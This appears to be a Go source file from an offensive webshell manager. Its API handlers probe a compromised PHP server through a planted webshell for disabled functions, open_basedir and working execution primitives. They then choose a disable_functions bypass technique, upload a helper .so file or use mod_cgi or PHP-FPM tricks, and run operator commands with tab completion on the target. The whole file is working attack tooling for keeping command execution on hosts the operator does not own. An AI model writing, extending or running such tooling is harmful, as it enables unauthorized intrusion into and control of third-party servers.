// bypass.go 是 Stage 8 的"PHP disable_functions 绕过"接口（对等 web PhpBypassController）：
// /api/php-bypass/{methods,probe,exec}。探测与执行都经 RawPayload 原文直发 PHP 源码。
package api

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"strings"
	"time"

	"aspartame/internal/engine"
	"aspartame/internal/engine/bypass"
	"aspartame/internal/engine/shell"
	"aspartame/internal/engine/terminal"
	"aspartame/internal/model"
)

type bypassRequest struct {
	Name    string `json:"name"`
	Command string `json:"command"`
	Method  string `json:"method"`
	Trigger string `json:"trigger"`
	Proxy   string `json:"proxy"`
	SOURL   string `json:"soURL"`
}

func decodeBypassRequest(w http.ResponseWriter, r *http.Request) (*bypassRequest, bool) {
	var req bypassRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return nil, false
	}
	return &req, true
}

// handlePhpBypassMethods 处理 GET /api/php-bypass/methods。
func (s *Server) handlePhpBypassMethods(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		methodNotAllowed(w, http.MethodGet)
		return
	}
	methods := make([]map[string]any, 0, len(bypass.AllMethods)+1)
	methods = append(methods, map[string]any{
		"id": "direct_exec", "label": "直接执行 (基线)", "category": "direct",
		"note": "不做绕过，直接用 webshell 自身的执行能力。",
	})
	for _, m := range bypass.AllMethods {
		methods = append(methods, methodToMap(m))
	}
	writeJSON(w, http.StatusOK, map[string]any{"success": true, "methods": methods})
}

func methodToMap(m bypass.Method) map[string]any {
	out := map[string]any{
		"id": m.ID, "label": m.Label, "category": m.Category,
		"versionHint": m.VersionHint, "note": m.Note,
	}
	if m.RequiresPrimitive != "" {
		out["requiresPrimitive"] = m.RequiresPrimitive
	}
	if len(m.RequiresAll) > 0 {
		out["requiresAll"] = m.RequiresAll
	}
	out["needsSO"] = bypass.MethodNeedsSO(m.ID)
	out["needsExtension"] = bypass.MethodNeedsExtensionSO(m.ID)
	return out
}

// handlePhpBypassProbe 处理 POST /api/php-bypass/probe：探测环境并推导可用手法。
func (s *Server) handlePhpBypassProbe(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	req, ok := decodeBypassRequest(w, r)
	if !ok {
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if !strings.EqualFold(strings.TrimSpace(card.Type), "PHP") {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "该面板仅支持 PHP 类型 webshell"})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 30*time.Second)
	defer cancel()
	resp := s.engine.Exec(ctx, card, "", engine.ExecOptions{RawPayload: bypass.ProbePHP, Timeout: 25 * time.Second})
	if resp == nil || !resp.OK || !strings.Contains(resp.Body, "===DISABLED===") {
		raw := ""
		if resp != nil {
			raw = resp.Body
		}
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false, "message": "未获取到环境信息（响应格式异常）", "raw": raw,
		})
		return
	}
	fields := bypass.ParseMarkers(resp.Body)
	working := bypass.WorkingPrimitives(fields)
	workingSet := map[string]bool{}
	for _, p := range working {
		workingSet[p] = true
	}
	available := make([]map[string]any, 0, len(bypass.AllMethods)+1)
	all := make([]map[string]any, 0, len(bypass.AllMethods)+1)
	// RB14：基线行标注实际可用的执行函数（对齐 Java「直接执行 [shell_exec]」）。
	directFuncs := directFunctions(working)
	directLabel := "直接执行 (基线)"
	directNote := "直接用 webshell 自身的执行能力，不做绕过。"
	if len(directFuncs) > 0 {
		directLabel = "直接执行 (基线) [" + directFuncs[0] + "]"
		directNote = "直接用 webshell 自身的执行能力，不做绕过；当前可用：" + strings.Join(directFuncs, "、") + "。"
	}
	direct := map[string]any{
		"id": "direct_exec", "label": directLabel, "category": "direct",
		"available": true, "note": directNote,
		"execFunction": firstOrEmpty(directFuncs),
	}
	available = append(available, direct)
	all = append(all, direct)
	for _, m := range bypass.AllMethods {
		e := methodToMap(m)
		ok := bypass.MethodAvailable(m, workingSet)
		if reason := bypass.MethodEnvReason(m, fields); reason != "" {
			ok = false
			e["reason"] = reason
		}
		e["available"] = ok
		if !ok && e["reason"] == nil {
			e["reason"] = bypass.UnavailableReason(m, fields, workingSet)
		}
		all = append(all, e)
		if ok {
			available = append(available, methodToMap(m))
		}
	}
	markers := map[string]string{}
	if v, ok := fields["DISABLED"]; ok {
		markers["DISABLED"] = v
	}
	for k, v := range fields {
		markers[k] = v
	}
	extensions := []string{}
	for _, e := range strings.Split(fields["EXTS"], ",") {
		if e = strings.TrimSpace(e); e != "" {
			extensions = append(extensions, e)
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success":           true,
		"disabledFunctions": fields["DISABLED"],
		"openBasedir":       fields["BASEDIR"],
		"version":           fields["VER"],
		"os":                fields["OS"],
		"extensions":        fields["EXTS"],
		"extensionsList":    extensions,
		"markers":           markers,
		"workingPrimitives": working,
		"availableMethods":  available,
		"methods":           all,
		// RB14：基线实际执行函数
		"directFunctions": directFuncs,
		"execFunction":    firstOrEmpty(directFuncs),
		// 终端自动绕过已经成功过的手法：面板可直接视为已验证，不用重复批量测试。
		"autoBypassMethod": s.engine.CachedPHPAutoBypass(card),
	})
}

// directFunctions 从可用原语里挑出「直接执行」类函数（顺序与 Java 一致：proc_open 优先）。
func directFunctions(working []string) []string {
	have := map[string]bool{}
	for _, w := range working {
		have[w] = true
	}
	var out []string
	for _, f := range []string{"proc_open", "shell_exec", "system", "exec", "passthru", "popen"} {
		if have[f] {
			out = append(out, f)
		}
	}
	return out
}

func firstOrEmpty(list []string) string {
	if len(list) == 0 {
		return ""
	}
	return list[0]
}

// handlePhpBypassExec 处理 POST /api/php-bypass/exec：按手法生成 payload 并执行一条命令。
func (s *Server) handlePhpBypassExec(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	req, ok := decodeBypassRequest(w, r)
	if !ok {
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if !strings.EqualFold(strings.TrimSpace(card.Type), "PHP") {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "该面板仅支持 PHP 类型 webshell"})
		return
	}
	if strings.TrimSpace(req.Command) == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "命令为空"})
		return
	}
	methodID := strings.TrimSpace(req.Method)
	if methodID == "" {
		methodID = "direct_exec"
	}
	ctx, cancel := context.WithTimeout(r.Context(), 30*time.Second)
	defer cancel()

	var payload string
	var resp *shell.Response
	if methodID == "direct_exec" {
		// 基线不是「把 whoami 当 PHP 源码直发」，而是走正常的命令翻译：
		// 探活得到 system/shell_exec/… 时用它执行；disable_functions=none 时
		// engine.Exec 会自动切到绕过路径。
		payload = req.Command
		resp = s.engine.Exec(ctx, card, req.Command, engine.ExecOptions{Timeout: 25 * time.Second})
	} else {
		var cleanup func()
		var failMsg string
		payload, cleanup, failMsg = s.buildBypassPayload(ctx, card, methodID, req.Command, req.Trigger, req.SOURL, req.Proxy, transferID(r))
		defer cleanup()
		if failMsg != "" {
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": failMsg, "method": methodID})
			return
		}
		resp = s.engine.Exec(ctx, card, "", engine.ExecOptions{RawPayload: payload, Timeout: 25 * time.Second})
	}
	if resp == nil || !resp.OK {
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false, "message": "执行失败：目标无响应", "payload": payload, "method": methodID,
		})
		return
	}
	result := resp.Body
	fallback := ""
	// RB13：结果为空 → 自动回退直接执行一次；仍为空则给出与 Java 同款提示。
	// payload 自带成功标记/返回值自检的手法，空回显就是命令本身没有输出，不该误判。
	if strings.TrimSpace(result) == "" && !bypass.EmptyIsSuccess(methodID) {
		if methodID != "direct_exec" {
			resp2 := s.engine.Exec(ctx, card, req.Command, engine.ExecOptions{Timeout: 25 * time.Second})
			if resp2 != nil && resp2.OK && strings.TrimSpace(resp2.Body) != "" {
				result = resp2.Body
				fallback = "direct_exec"
			}
		}
		if strings.TrimSpace(result) == "" {
			writeJSON(w, http.StatusOK, map[string]any{
				"success": true,
				"result":  "",
				"method":  methodID,
				"payload": payload,
				"empty":   true,
				"message": "命令执行返回为空……该手法在此目标上可能不适用，请切换方式（可先试「直接执行 (基线)」）。",
			})
			return
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true, "result": result, "method": methodID, "payload": payload,
		"fallback": fallback,
	})
}

// buildBypassPayload 按手法生成 payload，并返回 .so 等临时文件的清理函数。
// 手法前置条件不满足时返回 failMsg（payload 为空）。
func (s *Server) buildBypassPayload(ctx context.Context, card *model.Card, methodID, command, trigger, soURL, proxy, tid string) (string, func(), string) {
	cleanup := func() {}
	var files []string
	switch {
	case bypass.MethodNeedsSO(methodID):
		so, err := s.prepareRemoteSO(ctx, card, soURL, proxy, tid)
		if err != nil {
			return "", cleanup, "准备 .so 失败：" + err.Error() + "（可在创建绕过卡片时手动导入 .so）"
		}
		files = []string{so}
		cleanup = func() {
			cctx, ccancel := context.WithTimeout(context.Background(), 20*time.Second)
			defer ccancel()
			_ = s.engine.Files().Delete(cctx, card, so, false)
		}
	case bypass.MethodNeedsExtensionSO(methodID):
		files = bypass.ParseFiles(card.BypassFiles)
		if len(files) == 0 || strings.TrimSpace(files[0]) == "" {
			return "", cleanup, "该手法需要与目标 PHP ABI 匹配的扩展 .so（导出 hello_world），请先在创建绕过卡片时导入"
		}
	case methodID == "m_modcgi":
		name := bypass.ModCgiScriptName(card.Name + "\x00" + card.URL)
		files = []string{name, bypass.ModCgiScriptURL(card.URL, name)}
	case methodID == "m_fpm":
		files = []string{card.Password}
	}
	return bypass.BuildPayloadWith(methodID, command, files, trigger), cleanup, ""
}

// handlePhpBypassComplete 处理 POST /api/php-bypass/complete：按当前手法在目标上执行
// 终端同款补全探测，返回命令/文件名候选（让 bypass 的执行命令输入也能 Tab 补全）。
func (s *Server) handlePhpBypassComplete(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	req, ok := decodeBypassRequest(w, r)
	if !ok {
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if !strings.EqualFold(strings.TrimSpace(card.Type), "PHP") {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "该面板仅支持 PHP 类型 webshell"})
		return
	}
	methodID := strings.TrimSpace(req.Method)
	if methodID == "" {
		methodID = "direct_exec"
	}
	ctx, cancel := context.WithTimeout(r.Context(), 30*time.Second)
	defer cancel()

	windows := s.ensureCardOS(ctx, card).IsWindows()
	cwd := strings.TrimSpace(card.WebshellDir)
	if cwd == "" {
		cwd = "."
	}
	probe := terminal.CompletionProbe(req.Command, cwd, windows)

	var resp *shell.Response
	if methodID == "direct_exec" {
		resp = s.engine.Exec(ctx, card, probe, engine.ExecOptions{Timeout: 25 * time.Second})
	} else {
		payload, cleanup, failMsg := s.buildBypassPayload(ctx, card, methodID, probe, req.Trigger, req.SOURL, req.Proxy, transferID(r))
		defer cleanup()
		if failMsg != "" {
			writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": failMsg, "method": methodID})
			return
		}
		resp = s.engine.Exec(ctx, card, "", engine.ExecOptions{RawPayload: payload, Timeout: 25 * time.Second})
	}
	if resp == nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标无响应", "method": methodID})
		return
	}
	body := resp.Body
	if body == "" {
		body = resp.RawBody
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success":    true,
		"method":     methodID,
		"candidates": terminal.ParseCompletion(body, req.Command, windows),
	})
}
